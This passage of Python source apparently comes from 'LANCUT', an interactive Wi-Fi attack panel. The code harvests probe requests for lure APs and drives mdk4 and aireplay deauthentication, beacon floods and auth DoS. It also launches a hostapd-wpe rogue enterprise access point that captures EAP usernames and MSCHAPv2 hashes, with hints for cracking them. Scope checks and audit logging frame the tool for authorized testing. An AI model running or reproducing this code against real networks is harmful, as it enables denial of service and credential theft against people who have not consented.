    try:
        for r in range(secs, 0, -1):
            csv_live = _newest_csv(prefix)
            n = _count_probes(csv_live) if csv_live else 0
            print(f"\r  {DIM}listening… {r:3d}s left · "
                  f"{NEON_GREEN}{n}{RESET}{DIM} probed SSID(s) so far{RESET}   ",
                  end="", flush=True)
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        print()
        _stop(dump)
    csvf = _newest_csv(prefix) or (prefix + "-01.csv")
    probes = {}
    try:
        with open(csvf, encoding="utf-8", errors="ignore") as fh:
            body = fh.read()
        if "Station MAC" in body:
            sta = body.split("Station MAC", 1)[1]
            for line in sta.splitlines()[1:]:
                cols = [c.strip() for c in line.split(",")]
                if len(cols) >= 7 and cols[6]:
                    mac = cols[0]
                    for ssid in [s.strip() for s in cols[6].split(",") if s.strip()]:
                        probes.setdefault(ssid, set()).add(mac)
    except OSError:
        pass
    print()
    if not probes:
        warn("no probe requests captured (many modern phones randomize + probe "
             "less; try longer, or near busy devices).")
    else:
        ok(f"{len(probes)} probed SSID(s):")
        for ssid, macs in sorted(probes.items(), key=lambda kv: -len(kv[1])):
            print(f"    {NEON_PURPLE}{ssid:<28}{RESET} {GHOST}{len(macs)} device(s)"
                  f"{RESET}")
        info("clone one of these as an OPEN AP (known-beacon lure) and the device "
             "that saved it may auto-join.")
    ask("press Enter to return to the panel", default="")


def do_history(state):
    """Attack history — a timestamped log of every attack this panel ran and its
    outcome (honest: only what actually happened). Read it, or clear it."""
    _clear_screen()
    _top("// HISTORY", f"{GHOST}what you've run{RESET}")
    _bot()
    path = os.path.join(state["workdir"], "lancut_history.log")
    if not os.path.exists(path):
        warn("no history yet — actions get logged as you run them.")
        ask("press Enter", default=""); return
    with open(path, encoding="utf-8", errors="ignore") as fh:
        lines = fh.readlines()
    for ln in lines[-40:]:
        print("  " + ln.rstrip())
    print()
    info(f"{len(lines)} entry(ies) total · log: {path}")
    # Chain-of-custody: surface the structured RF-transmission audit and, loudly,
    # any on-air action that landed OUT of the configured scope.
    audit = _rf_audit_file(state["workdir"])
    if os.path.exists(audit):
        tx = oos = 0
        try:
            with open(audit, encoding="utf-8", errors="ignore") as fh:
                for jl in fh:
                    jl = jl.strip()
                    if not jl:
                        continue
                    tx += 1
                    try:
                        if json.loads(jl).get("in_scope") is False:
                            oos += 1
                    except ValueError:
                        pass
        except OSError:
            tx = 0
        if tx:
            info(f"RF-transmission audit: {BOLD}{tx}{RESET} on-air action(s) · "
                 f"{audit}")
            if oos:
                warn(f"{BOLD}{oos}{RESET} transmission(s) recorded OUT OF SCOPE — "
                     f"review before delivering the engagement report.")
    if ask("clear history? [y/N]", default="n").lower().startswith("y"):
        try:
            os.remove(path); ok("history cleared")
        except OSError:
            pass
    ask("press Enter to return to the panel", default="")


def log_history(state, line):
    """Append one honest, timestamped line to the attack history log."""
    try:
        path = os.path.join(state.get("workdir", "."), "lancut_history.log")
        with open(path, "a", encoding="utf-8") as fh:
            fh.write(f"{datetime.now():%Y-%m-%d %H:%M:%S}  {line}\n")
    except OSError:
        pass


def _rf_audit_file(workdir):
    return os.path.join(workdir or ".", "rf_actions.jsonl")


def load_rf_audit(workdir):
    """Every recorded on-air action (oldest-first) as a list of dicts — the
    chain-of-custody trail for the engagement report. Empty when none logged."""
    out = []
    try:
        with open(_rf_audit_file(workdir), encoding="utf-8", errors="ignore") as fh:
            for ln in fh:
                ln = ln.strip()
                if not ln:
                    continue
                try:
                    out.append(json.loads(ln))
                except ValueError:
                    continue
    except OSError:
        pass
    return out


def rf_audit(state, action, bssid=None, channel=None, detail=""):
    """Chain-of-custody record of a frame-TRANSMITTING action (deauth, WPS,
    PMKID/handshake capture, mdk4, evil-twin). Writes a structured JSONL line —
    timestamp, action, target BSSID/channel, and whether that BSSID was in scope
    — to `<workdir>/rf_actions.jsonl`, and mirrors a human line into the history
    log. This is the artifact a pentester hands over to prove every on-air action
    stayed inside the ROE. Honest by construction: it logs ONLY at real transmit
    points, records the actual target, and never claims an action that didn't run.
    Passive, listen-only work (plain scans, wash, PMF sniff) is deliberately NOT
    logged here — this file is specifically the record of what went on-air.
    `state` may be the full state dict or any dict carrying 'workdir'/'scope'."""
    workdir = (state or {}).get("workdir", ".")
    scope = (state or {}).get("scope") or []
    in_sc = None
    if bssid and scope:
        in_sc = in_scope(state, {"essid": "", "bssid": bssid})
    rec = {"ts": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
           "action": action, "bssid": (bssid or ""),
           "channel": ("" if channel is None else str(channel)),
           "in_scope": in_sc, "detail": detail}
    try:
        with open(_rf_audit_file(workdir), "a", encoding="utf-8") as fh:
            fh.write(json.dumps(rec) + "\n")
    except OSError:
        pass
    # Cross-panel bus: mirror this real on-air action to a stable shared path so a
    # defensive tool (AEGIS) can score its OWN detections against ground truth —
    # what LANCUT actually transmitted. Self-reported, best-effort, never passive.
    try:
        bus = os.path.join(os.path.expanduser("~/.local/share/wifi-arsenal"),
                           "activity.jsonl")
        os.makedirs(os.path.dirname(bus), exist_ok=True)
        with open(bus, "a", encoding="utf-8") as fh:
            fh.write(json.dumps({**rec, "tool": "lancut"}) + "\n")
    except OSError:
        pass
    tgt = f" {bssid}" if bssid else ""
    ch = f" ch{channel}" if channel is not None and channel != "" else ""
    flag = "" if in_sc is None else (" [in-scope]" if in_sc else " [OUT-OF-SCOPE]")
    log_history(state, f"TX {action}{tgt}{ch}{flag}"
                       f"{(' — ' + detail) if detail else ''}")


def wardrive_log(state, aps):
    """Append the current scan to a timestamped wardrive CSV — build a map of every
    AP seen over time (bssid, essid, security, channel, band, power). GPS columns
    are left blank honestly (no gpsd on this box); fill them if you add a receiver."""
    if not aps:
        return
    try:
        path = os.path.join(state.get("workdir", "."), "wardrive.csv")
        new = not os.path.exists(path)
        with open(path, "a", encoding="utf-8") as fh:
            if new:
                fh.write("timestamp,bssid,essid,security,channel,band,power,lat,lon\n")
            ts = f"{datetime.now():%Y-%m-%d %H:%M:%S}"
            for a in aps:
                s = classify_security(a)
                fh.write(",".join(_csv_cell(x) for x in (
                    ts, a.get("bssid", ""), a.get("essid", ""), s["label"],
                    a.get("channel", ""), band_of(a), a.get("power", ""), "", "")) + "\n")
    except OSError:
        pass


def do_mdk4(state):
    """mdk4 active toolkit — a second, stronger TX engine: a hard deauth (mode d,
    often drops clients aireplay can't), a beacon flood for testing (mode b), and
    an auth DoS stress test for YOUR OWN AP (mode a). Loud; injection + authorized
    use only. Honest capability gate; nothing runs without a real radio."""
    _clear_screen()
    _top("// MDK4 TOOLKIT", f"{GHOST}strong active TX — authorized use{RESET}")
    _bot()
    if state.get("offline") or not state.get("iface"):
        warn("needs a monitor-mode radio."); ask("press Enter", default=""); return
    if not shutil.which("mdk4"):
        warn("mdk4 not installed (sudo pacman -S mdk4)"); ask("press Enter", default=""); return
    if injection_blocked(state, "mdk4"):
        ask("press Enter", default=""); return
    iface = state["iface"]
    print(noise_line("7", state))
    print(f"  {NEON_CYAN}1{RESET} Hard deauth a target  {GHOST}(mode d — stronger "
          f"than aireplay){RESET}")
    print(f"  {NEON_CYAN}2{RESET} Beacon spam — your own SSID names  "
          f"{GHOST}(mode b · channel-pinned){RESET}")
    print(f"  {NEON_CYAN}3{RESET} Auth DoS your own AP (stress test)  {GHOST}(mode a){RESET}")
    c = ask("choice (Enter = back)", default="").strip()
    if not c:
        return
    _boost_tx(iface)
    try:
        if c == "1":
            ap, _cl = pick_target(state)
            if not ap:
                return
            ch = str(ap["channel"]).strip()
            band = band_of(ap)
            if band in ("5", "6"):
                warn(f"target is {band} GHz — a 2.4 GHz-only sniffer (ESP32 "
                     f"Marauder) CANNOT see frames here. Use a 2.4 GHz target to "
                     f"verify on the Marauder.")
            run(["iw", "dev", iface, "set", "channel", ch])
            _warn_if_pmf(iface, ap["bssid"], ch)
            secs = ask_int("seconds (0 = until Ctrl-C, max 1h)", 0, 3600, default=30)
            info(f"HARD deauth on {BOLD}{ap['essid']}{RESET} ({ap['bssid']}, "
                 f"ch {ch}) — mdk4 (traffic-based) + continuous broadcast so it "
                 f"ALWAYS transmits. {CYAN}Ctrl-C{RESET}")
            _run_mdk4_deauth(state, ap, secs)
            rf_audit(state, "mdk4-deauth", ap["bssid"], ap.get("channel"),
                     detail=(ap.get("essid") or ""))
        elif c == "2":
            # Beacon spam — YOUR OWN SSID names (or auto), pinned to one channel so
            # your Marauder beacon-sniffer on that channel sees every one.
            if ask("beacon names: [c]ustom (type your own) or [a]uto LANCUT-TEST?",
                   default="c").strip().lower().startswith("a"):
                n = ask_int("how many fake APs (1-256)", 1, 256, default=20)
                ssids = [f"LANCUT-TEST-{i:02d}" for i in range(n)]
            else:
                info("type beacon SSIDs — comma-separated and/or one per line; "
                     "blank line when done (spaces/emoji OK):")
                ssids = []
                while len(ssids) < 200:
                    line = ask(f"ssid(s) [{len(ssids)} so far]", default="").strip()
                    if not line:
                        break
                    ssids += [s.strip() for s in line.split(",") if s.strip()]
                ssids = list(dict.fromkeys(ssids))[:200]
                if not ssids:
                    warn("no names entered — nothing to spam.")
                    raise KeyboardInterrupt
            hop = ask("flood [p]inned to one channel (for a fixed sniffer) or "
                      "[h]op across all channels (spray 2.4+5 GHz)?",
                      default="p").strip().lower().startswith("h")
            freqs = []
            if hop:
                freqs = supported_frequencies(iface_phy(iface), want=("24", "5"),
                                              tx_only=True)
                if not freqs:
                    warn("this card exposes no TX channels to hop — pinning instead.")
                    hop = False
            secs = ask_int("seconds (0 = until Ctrl-C, max 1h)", 0, 3600, default=0)
            names = _write_tmp_wordlist(state["workdir"], "_beacon_ssids.txt",
                                        ssids)
            if not hop:
                bch = ask_int("channel to flood (1-177; match your sniffer)", 1, 177,
                              default=6)
                run(["iw", "dev", iface, "set", "channel", str(bch)])
                info(f"beacon spam — {BOLD}{len(ssids)}{RESET} SSID(s) PINNED to "
                     f"channel {bch} {GHOST}(put your Marauder beacon sniffer on ch "
                     f"{bch} to see them){RESET} … {CYAN}Ctrl-C{RESET}")
                if len(ssids) <= 12:
                    info("names: " + ", ".join(ssids))
                # -c <ch> pins the fakes to ONE channel (no -h) so a sniffer parked
                # there sees them all, instead of mdk4 hopping all 14 and the sniffer
                # only catching stray glimpses.
                _run_mdk4(["mdk4", iface, "b", "-f", names, "-c", str(bch),
                           "-s", "100"], secs)
                rf_audit(state, "mdk4-beacon-spam", None, bch,
                         detail=f"{len(ssids)} SSID(s)")
            else:
                info(f"beacon spam — {BOLD}{len(ssids)}{RESET} SSID(s) HOPPING "
                     f"{len(freqs)} channels across 2.4+5 GHz "
                     f"{GHOST}(a channel-hopping sniffer catches them on any band)"
                     f"{RESET} … {CYAN}Ctrl-C{RESET}")
                if len(ssids) <= 12:
                    info("names: " + ", ".join(ssids))
                # No -c: mdk4 transmits on whatever channel the interface is on, and
                # a background hopper retunes the interface across every TX channel
                # the card supports — so the fake beacons spray all bands (driver-
                # agnostic, works where mdk4's own channel list does not).
                _stop_hop = threading.Event()

                def _beacon_hopper():
                    i = 0
                    while not _stop_hop.is_set():
                        run(["iw", "dev", iface, "set", "freq",
                             str(freqs[i % len(freqs)])], timeout=5)
                        i += 1
                        _stop_hop.wait(0.4)

                _ht = threading.Thread(target=_beacon_hopper, daemon=True)
                _ht.start()
                try:
                    _run_mdk4(["mdk4", iface, "b", "-f", names, "-s", "100"], secs)
                finally:
                    _stop_hop.set(); _ht.join(timeout=2)
                rf_audit(state, "mdk4-beacon-spam", None, None,
                         detail=f"{len(ssids)} SSID(s) hopping {len(freqs)} channels")
        elif c == "3":
            ap, _cl = pick_target(state)
            if not ap:
                return
            if not ask(f"auth-DoS {ap['essid']} — ONLY do this to your own AP. "
                       f"confirm? [y/N]", default="n").lower().startswith("y"):
                return
            secs = ask_int("seconds (1-600)", 1, 600, default=20)
            run(["iw", "dev", iface, "set", "channel", str(ap["channel"]).strip()])
            info(f"auth DoS {ap['essid']} … {CYAN}Ctrl-C{RESET}")
            _run_mdk4(["mdk4", iface, "a", "-a", ap["bssid"]], secs)
            rf_audit(state, "mdk4-auth-dos", ap["bssid"], ap.get("channel"),
                     detail=(ap.get("essid") or ""))
    except KeyboardInterrupt:
        warn("stopped")
    ask("press Enter to return to the panel", default="")


def _run_mdk4_deauth(state, ap, secs):
    """Hard deauth that ALWAYS transmits, so a sniffer (e.g. an ESP32 Marauder) on
    the same 2.4 GHz channel really sees it.

    mdk4 mode d is TRAFFIC-TRIGGERED — on its own it only deauths stations it sees
    sending data, so against an idle client it emits almost nothing (the reason a
    Marauder showed nothing). Fix: (1) correct syntax — `d -b <blacklist file> -c
    <ch>` (the old `-B <bssid>` isn't a mode-d flag), and (2) run a continuous
    aireplay broadcast+client deauth every second IN PARALLEL, which fires whether
    or not a client is talking — guaranteed, Marauder-visible deauth frames."""
    iface = state["iface"]
    bssid, ch = ap["bssid"], str(ap["channel"]).strip()
    clients = _ap_clients(state, ap)
    # mdk4 mode d, correct targeting: blacklist file holding the target BSSID.
    bl = _write_tmp_wordlist(state["workdir"], "_mdk4_deauth.txt", [bssid])
    mp = None
    if bl and shutil.which("mdk4"):
        mp = subprocess.Popen(["mdk4", iface, "d", "-b", bl, "-c", ch,
                               "-s", "1024"],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                              start_new_session=True)
    sent = 0
    start = time.time()
    try:
        while True:
            if secs and time.time() - start >= secs:
                break
            # Always-on broadcast + every known client (fires with zero traffic).
            _blast_deauth(iface, bssid, "FF:FF:FF:FF:FF:FF", 8, clients)
            sent += 8 * (1 + len(clients))
            el = int(time.time() - start)
            left = f"{int(secs - el):3d}s left" if secs else f"{el:3d}s"
            print(f"\r  {RED}⚡{RESET} mdk4 + broadcast deauth → "
                  f"{BOLD}{ap['essid']}{RESET}  {GHOST}~{sent} frames · "
                  f"{left}{RESET}   ", end="", flush=True)
            _opsec_jitter()
    except KeyboardInterrupt:
        pass
    finally:
        print()
        if mp:
            _stop(mp)
    ok(f"stopped — mdk4 + ~{sent} broadcast/targeted deauth frames sent")


def _run_mdk4(cmd, secs):
    """Run an mdk4 attack for `secs` (0 = until Ctrl-C), then stop it cleanly."""
    # own process group → _stop kills the whole mdk4 flood, nothing left on-air.
    p = subprocess.Popen(cmd, start_new_session=True)
    try:
        if secs:
            deadline = time.time() + secs
            while time.time() < deadline and p.poll() is None:
                time.sleep(0.5)
        else:
            p.wait()
    except KeyboardInterrupt:
        pass
    finally:
        _stop(p)


def _hostapd_wpe_assets():
    """Locate the REAL hostapd-wpe TLS cert/key + eap_user on this box. The Arch
    package ships only the binary, so these usually must be generated once — return
    None when they're missing so the caller refuses honestly (no fake AP). Returns
    {eap, ca, server} with existing paths, or None."""
    _cfg = os.path.join(SUITE_DIR, "config")
    eap = next((p for p in ("/etc/hostapd-wpe/hostapd-wpe.eap_user",
                            "/etc/hostapd/hostapd.eap_user",
                            os.path.join(_cfg, "hostapd-wpe.eap_user"))
                if os.path.exists(p)), None)
    if not eap:
        return None
    for d in ("/etc/hostapd-wpe/certs", "/etc/hostapd/certs",
              os.path.join(_cfg, "certs")):
        ca, srv = os.path.join(d, "ca.pem"), os.path.join(d, "server.pem")
        if os.path.exists(ca) and os.path.exists(srv):
            return {"eap": eap, "ca": ca, "server": srv}
    return None


def _gen_hostapd_wpe_assets():
    """One-time hostapd-wpe TLS cert + eap_user, generated LOCALLY with openssl (no
    network, no 3rd-party code) into the suite config. Returns the assets dict or
    None — honest: only succeeds if the files really got written; if the config is
    off, hostapd-wpe simply won't start and the caller refuses (no fake AP)."""
    if not shutil.which("openssl"):
        return None
    cfg = os.path.join(SUITE_DIR, "config")
    certs = os.path.join(cfg, "certs")
    try:
        os.makedirs(certs, exist_ok=True)
    except OSError:
        return None
    key, ca = os.path.join(certs, "key.pem"), os.path.join(certs, "ca.pem")
    srv, eap = os.path.join(certs, "server.pem"), \
        os.path.join(cfg, "hostapd-wpe.eap_user")
    info("generating RADIUS TLS cert (local openssl, one-time) …")
    run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
         "-keyout", key, "-out", ca, "-days", "3650", "-subj", "/CN=RADIUS"])
    if not (os.path.exists(key) and os.path.exists(ca)):
        warn("openssl did not produce the cert — leaving it unset (no fake AP).")
        return None
    try:
        with open(srv, "wb") as o:
            for p in (key, ca):
                with open(p, "rb") as f:
                    o.write(f.read())
        src = next((p for p in ("/etc/hostapd/hostapd.eap_user",
                                "/etc/hostapd-wpe/hostapd-wpe.eap_user")
                    if os.path.exists(p)), None)
        if src:
            shutil.copy(src, eap)
        else:                                   # standard hostapd-wpe eap_user
            with open(eap, "w", encoding="utf-8") as f:
                f.write("*\tPEAP,TTLS,TLS,FAST,MD5,GTC,MSCHAPV2\n"
                        "\"t\"\tTTLS-MSCHAPV2,MSCHAPV2,MD5,GTC,TTLS,"
                        "TTLS-MSCHAPV2,FAST-MSCHAPV2\t\"pass\"\t[2]\n")
    except OSError:
        return None
    ok(f"hostapd-wpe assets ready → {cfg}")
    return _hostapd_wpe_assets()


def do_enterprise(state):
    """Enterprise (802.1X) evil twin — stand up a rogue RADIUS/AP with hostapd-wpe
    and CAPTURE the EAP identity + MSCHAPv2 challenge/response a client leaks when
    it tries to auth. That hash is then crackable offline (asleap/hashcat -m 5500).
    This is the ONLY password path for WPA-Enterprise (there's no PSK). Hard-gated,
    honest; needs AP mode + injection + hostapd-wpe. Nothing faked."""
    _clear_screen()
    _top("// ENTERPRISE EAP", f"{GHOST}802.1X credential capture{RESET}")
    for ln in _wrap("WPA-Enterprise has NO pre-shared key. A rogue hostapd-wpe AP "
                    "makes a client attempt EAP auth and logs its username + the "
                    "MSCHAPv2 challenge/response — crack that offline for the "
                    "password.", PANEL_W - 4):
        _row(f" {GHOST}{ln}{RESET}")
    _bot()
    if state.get("offline") or not state.get("iface"):
        warn("needs a live radio."); ask("press Enter", default=""); return
    if not shutil.which("hostapd-wpe"):
        warn("hostapd-wpe not installed."); ask("press Enter", default=""); return
    iface = state["iface"]
    if injection_blocked(state, "Enterprise EAP"):
        ask("press Enter", default=""); return
    if not _supports_ap(iface):
        err("this radio can't host an AP — needs an AP-capable card."); ask("press Enter", default=""); return
    assets = _hostapd_wpe_assets()
    if not assets:
        err("hostapd-wpe has no TLS certs + eap_user yet (the Arch package ships "
            "only the binary).")
        if ask("generate them now? (local openssl, one-time, no network) [Y/n]",
               default="y").lower().startswith("y"):
            assets = _gen_hostapd_wpe_assets()
        if not assets:
            cfg = os.path.join(SUITE_DIR, "config")
            info("manual setup, then re-run:")
            info(f"  mkdir -p {cfg}/certs && cd {cfg}/certs")
            info("  openssl req -x509 -newkey rsa:2048 -nodes -keyout key.pem "
                 "-out ca.pem -days 3650 -subj '/CN=RADIUS'")
            info("  cat key.pem ca.pem > server.pem   # combined key+cert")
            info(f"  cp /etc/hostapd/hostapd.eap_user "
                 f"{cfg}/hostapd-wpe.eap_user")
            ask("press Enter", default=""); return
    essid = ask("ESSID to clone (the enterprise network name)", default="").strip()
    if not essid:
        return
    ch = str(ask_int("channel", 1, 177, default=1))
    conf = os.path.join(state["workdir"], "et_wpe.conf")
    logf = os.path.join(state["workdir"], f"eap_creds_{datetime.now():%Y%m%d_%H%M%S}.log")
    # hostapd-wpe needs a MANAGED iface, not the wlanNmon monitor vif — pointing
    # it at the monitor vif makes it exit instantly. Resolve a managed iface on
    # the same phy (like the Evil-Twin path); fall back to the monitor vif only
    # if the phy has nothing else (hostapd then flips its type itself).
    ap_iface = managed_iface_on_phy(iface_phy(iface), fallback=iface)
    nm = False
    try:
        with open(conf, "w", encoding="utf-8") as f:
            f.write(f"interface={ap_iface}\nssid={essid}\nchannel={ch}\n"
                    "hw_mode=g\nieee8021x=1\neap_server=1\n"
                    f"eap_user_file={assets['eap']}\n"
                    f"ca_cert={assets['ca']}\n"
                    f"server_cert={assets['server']}\n"
                    f"private_key={assets['server']}\n"
                    "private_key_passwd=whatever\nwpa=2\nwpa_key_mgmt=WPA-EAP\n"
                    "rsn_pairwise=CCMP\n")
        nm = _nm_unmanage(ap_iface)
        _boost_tx(ap_iface)
        with open(logf, "w", encoding="utf-8") as lg:
            p = subprocess.Popen(["hostapd-wpe", conf], stdout=lg,
                                 stderr=subprocess.STDOUT)
            # Prove the rogue AP actually came up before claiming it's on air —
            # otherwise a startup failure (bad channel/country/busy radio) would
            # be silently mis-reported later as "no client attempted auth".
            alive, tail = _proc_up_or_log(p, logf, 3)
            if not alive:
                _stop(p)
                err("hostapd-wpe never came up (it exited at startup) — the rogue "
                    f"AP is NOT on air on {ap_iface}.")
                if tail:
                    for ln in tail.splitlines()[-6:]:
                        print(f"    {DIM}{ln}{RESET}")
                info("common causes: channel not allowed for the regulatory "
                     "domain, radio busy, or the iface can't host an AP.")
                raise KeyboardInterrupt
            info(f"rogue enterprise AP '{essid}' is UP on {ap_iface} — captured "
                 f"creds append to {os.path.basename(logf)}. "
                 f"{CYAN}Ctrl-C to stop.{RESET}")
            try:
                while p.poll() is None:
                    time.sleep(0.5)
            except KeyboardInterrupt:
                warn("stopping")
            finally:
                _stop(p)
        creds = ""
        try:
            with open(logf, encoding="utf-8", errors="ignore") as fh:
                creds = "".join(ln for ln in fh
                                if any(k in ln for k in ("username", "challenge",
                                                         "response", "NETNTLM",
                                                         "password")))
        except OSError:
            pass
        if creds.strip():
            ok("captured EAP material:")
            print(creds)
            info("crack MSCHAPv2 with: hashcat -m 5500 (NETNTLM) or asleap.")
            log_history(state, f"enterprise EAP capture '{essid}' → creds logged")
        else:
            warn("no EAP credentials captured (no client attempted auth).")
    except Exception as exc:  # noqa: BLE001
        err(f"enterprise EAP error: {exc}")
    finally:
        if nm:
            _nm_remanage(ap_iface)
        try:
            os.remove(conf)
        except OSError:
            pass
    ask("press Enter to return to the panel", default="")


_SECTION_TOGGLES = {"r": "RECON", "a": "ATTACK", "c": "CRACK",
                    "e": "ENGAGE", "s": "SYSTEM"}


def _toggle_section(state, letter):
    """Fold/unfold a menu section (persisted in settings). /r /a /c /e /s."""
    name = _SECTION_TOGGLES.get(letter)
    if not name:
        return
    col = list(state.get("collapsed", []))
    if name in col:
        col.remove(name)
    else:
        col.append(name)
    state["collapsed"] = col
    save_settings(state)


def panel_loop(state):
    """Main interactive loop, shared by RF and offline modes."""
    # Lean key set. Merged actions reach their sub-flows by a prompt:
    #   z Silent → single or wide-net Harvest · a Auto → single or batch Attack-all
    #   x Smart crack → auto pipeline or manual wordlists · 4 Card → + advisor
    #   ? Help → includes the methodology. Nothing was lost, just unified.
    actions = {
        "1": do_scan, "2": do_capture, "3": do_deauth,
        "4": do_cardcheck, "5": do_pmkid, "6": do_convert,
        "8": do_list, "w": do_wordlists,
        "g": do_forge, "a": do_auto, "x": do_smartcrack,
        "r": do_results, "p": do_wps, "v": do_verify,
        "c": do_scope, "o": do_report,
        "s": do_settings, "z": do_silent,
        "?": do_help, "n": do_noise, "e": do_eviltwin,
        "u": do_inspect, "f": do_switch_adapter,
        "j": do_identity, "k": do_panic, "i": do_needs,
        "m": do_channels, "b": do_crack_all,
        "y": do_autopwn, "h": do_probes, "d": do_cracklab,
        "7": do_mdk4, "9": do_history, "0": do_enterprise,
        "t": _cycle_theme, "l": _cycle_layout,   # on-the-fly look switching
    }
    while True:
        # Interactive navigator (arrows + mouse + hotkeys) when enabled and a
        # real terminal is present; otherwise the classic typed panel. Both
        # return the same action key, so dispatch below is identical.
        if state.get("nav", "hybrid") != "classic" and _nav_available():
            choice = _nav_panel(state)
        else:
            choice = panel(state)
        if choice in ("q", "quit", "exit"):
            _clear_screen()          # leave a clean terminal on the way out
            break
        # Collapse/expand a menu section: /r /a /c /e /s (persisted). Just redraws.
        if len(choice) == 2 and choice[0] == "/":
            _toggle_section(state, choice[1])
            continue
        if state.get("offline") and choice in RF_KEYS:
            warn("that needs a monitor-mode adapter + root — unavailable in "
                 "offline mode")
            info("on a phone: Kali NetHunter (root + custom kernel) with an "
                 "external USB-C adapter that supports monitor mode "
                 "(e.g. RTL8812AU / Alfa).")
            ask("press Enter to return to the panel", default="")
            continue
        action = actions.get(choice)
        if action:
            _clear_screen()          # every function starts on a clean screen
            try:
                action(state)
            except KeyboardInterrupt:
                print()
                warn("action interrupted")
                ask("press Enter to return to the panel", default="")
            _clear_screen()          # wipe its output before the panel redraws
        else:
            warn("unknown choice")


def auto_tune(state):
    """Read the adapter's REAL capabilities and auto-configure the best working
    setup for whatever hardware is present — zero config, OPSEC-first.

    Injecting card  → ACTIVE posture: max TX power the driver allows, all attacks.
    Non-injecting   → SILENT posture: passive capture only, ZERO transmission
                      (the AP never sees you — max OPSEC, and all this card can
                      do anyway). Active probing is forced off so nothing leaks.
    Everything here is detected live and real — no assumed capabilities. Sets
    state['posture'] to 'active' or 'silent'."""
    iface = state.get("iface")
    if not iface:
        return
    drv = card_driver(iface)
    inj = state.get("injection")
    caps = probe_capabilities(state)       # detect once, cache in state['caps']
    five, six, ap_ok = caps["b5"], caps["b6"], caps["ap"]
    mac = get_mac(iface) or "?"
    rand = _mac_hidden(state, mac)

    def line(k, v):
        _row(f"{GHOST}{k}{RESET}", v)

    _top()
    _row(f"{NEON_PINK}{BOLD}⚙ AUTO-TUNE{RESET}",
         f"{GHOST}{drv}{RESET}")
    _sep()
    if inj is True:
        state["posture"] = "active"
        dbm = _max_txpower(iface)       # real set + readback
        line("injection", f"{GREEN}● working{RESET}")
        line("posture", f"{GREEN}ACTIVE{RESET} — WPS · deauth · PMKID + passive")
        line("tx power", f"{NEON_GREEN}{dbm} dBm{RESET} (card-reported)"
             if dbm else f"{GHOST}driver max requested{RESET}")
    else:
        state["posture"] = "silent"
        state["active"] = False          # no probe TX — stay silent
        line("injection", f"{RED}● not working{RESET}")
        line("posture", f"{NEON_YELLOW}SILENT{RESET} — passive capture only, "
             f"zero TX")
        line("opsec", f"{NEON_GREEN}you transmit nothing — the AP never sees "
             f"you{RESET}")
    # Honesty + capability: a saved scan band this card can't do ('6' or 'all'
    # on a radio with no 6 GHz) would silently fall back to a 2.4/5 GHz sweep
    # every scan while the UI still claimed "6 GHz". Correct it to the real best
    # this card supports so the setting is truthful and you get FULL 2.4+5 GHz
    # reach (everything this hardware can do) with no mis-targeting.
    if not six and state.get("band") in ("6", "all"):
        state["band"] = "abg" if five else "bg"
        save_settings(state)
        line("band fix", f"{NEON_YELLOW}'6 GHz' needs a Wi-Fi 6E radio this card "
             f"lacks → set to {('2.4+5' if five else '2.4')} GHz (full reach){RESET}")
    bands = "2.4" + (" + 5" if five else "") + (" + 6" if six else "") + " GHz"
    if not five:
        bands += " (2.4 only — card limit)"
    line("bands", bands)
    line("AP/host mode", f"{NEON_GREEN}yes{RESET} {GHOST}— Evil Twin available{RESET}"
         if ap_ok else f"{GHOST}no — Evil Twin greyed out{RESET}")
    line("MAC", f"{NEON_GREEN}randomized{RESET}  {GHOST}{mac}{RESET}" if rand
         else f"{RED}REAL — randomize off (settings k){RESET}")
    _row(f"{GHOST}auto-gating{RESET}",
         f"{NEON_GREEN}on{RESET} {GHOST}— the menu only lights what this card "
         f"can do{RESET}")
    _bot()


def do_selftest():
    """Prove the tool actually works, honestly, with no live radio required.

    1) OFFLINE CRACK — generates a cryptographically REAL WPA PMKID for a known
       password (stdlib PBKDF2+HMAC-SHA1, the exact WPA derivation) and cracks it
       with the real engine. A pass means the whole convert→crack→read path works.
    2) ONLINE READINESS — reports, per active attack, whether its tools are
       installed; injection itself is confirmed by Card Check (4) once the
       adapter is plugged in. Nothing here is faked."""
    import hashlib
    import hmac
    import secrets
    import tempfile

    print()
    _top()
    _row(f"{NEON_PINK}{BOLD}🧪 LANCUT SELF-TEST{RESET}",
         f"{GHOST}proves the pipeline, no radio needed{RESET}")
    _bot()

    # ── 0. CORE LOGIC — known-answer checks on the pure brains of the panel
    #       (PIN math, vendor routing, parsers, scope, deliverable). No radio,
    #       no external tools — these must ALWAYS pass. ──
    print(f"\n  {NEON_CYAN}{BOLD}▌ CORE LOGIC (known-answer){RESET}")
    logic_ok = True

    def _check(label, cond):
        nonlocal logic_ok
        if cond:
            print(f"    {GREEN}✓{RESET} {GHOST}{label}{RESET}")
        else:
            logic_ok = False
            print(f"    {RED}✗{RESET} {BOLD}{label}{RESET}")

    _sb = "8C:83:94:A0:B1:11"
    _lab = wps_pin_candidates_labeled(_sb)
    # Universal: every candidate is an 8-digit numeric PIN. Stronger: every
    # COMPUTED PIN carries a valid WPS checksum (factory-default & DB literals
    # are documented hardcoded PINs routers take verbatim — not checksum-bound).
    _computed = {"ComputePIN", "D-Link", "D-Link+1", "ASUS", "Airocon",
                 "EasyBox"}
    _check("all PINs 8-digit; computed PINs checksum-valid",
           bool(_lab)
           and all(len(p) == 8 and p.isdigit() for p, _ in _lab)
           and all(_wps_checksum(int(p[:7])) == int(p[7])
                   for p, lab in _lab if lab in _computed))
    _base = wps_pin_candidates(_sb)
    _dl = wps_pin_candidates(_sb, None, "D-Link International")
    _check("vendor float reorders without dropping a PIN",
           sorted(_base) == sorted(_dl) and _base != _dl)
    _check("vendor profiling classifies families",
           vendor_pin_profile("D-Link")[1] == "D-Link" and
           vendor_pin_profile("ASUSTek COMPUTER")[1] == "ASUS" and
           vendor_pin_profile("Nokia")[0] == "")
    _arc = wps_pin_candidates(_sb, "1234", "Arcadyan Corporation")
    _check("Arcadyan serial PIN floats to the very top",
           _arc[0] == _arcadyan_pin("1234", "b111"))
    _row_csv = ("AA:BB:CC:DD:EE:FF, t, t, 6, 130, WPA2, CCMP, PSK, -40, 1, 0, "
                "0.0.0.0, 9, cafe, bar,  ")
    _check("comma-in-SSID parsed intact",
           _airodump_essid(_row_csv, [c.strip() for c in _row_csv.split(",")])
           == "cafe, bar")
    _check("scope is EXACT, not substring (+ glob, + BSSID)",
